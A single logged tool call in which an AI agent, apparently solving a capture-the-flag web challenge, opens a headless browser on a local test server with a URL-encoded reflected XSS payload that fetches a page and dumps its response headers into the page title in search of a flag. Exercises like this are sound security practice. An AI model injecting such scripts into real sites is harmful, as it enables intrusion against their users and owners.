# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, use XSS to fetch page and enumerate all response headers for flag","directly_call_identifier":"xss_fetch_headers_discover_flag","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"xss-flag-probe","timeout":15,"url":"http://127.0.0.1:32824/page?name=%3Cbody%20onload%3Dfetch%28%27%2Fpage%3Fname%3D1%27%29.then%28function%28r%29%7Bdocument.title%3DArray.from%28r.headers%29.map%28function%28h%29%7Breturn%20h%5B0%5D%2B%27%3D%27%2Bh%5B1%5D%7D%29.join%28%27%7C%27%29%7D%29%3E"}}
```

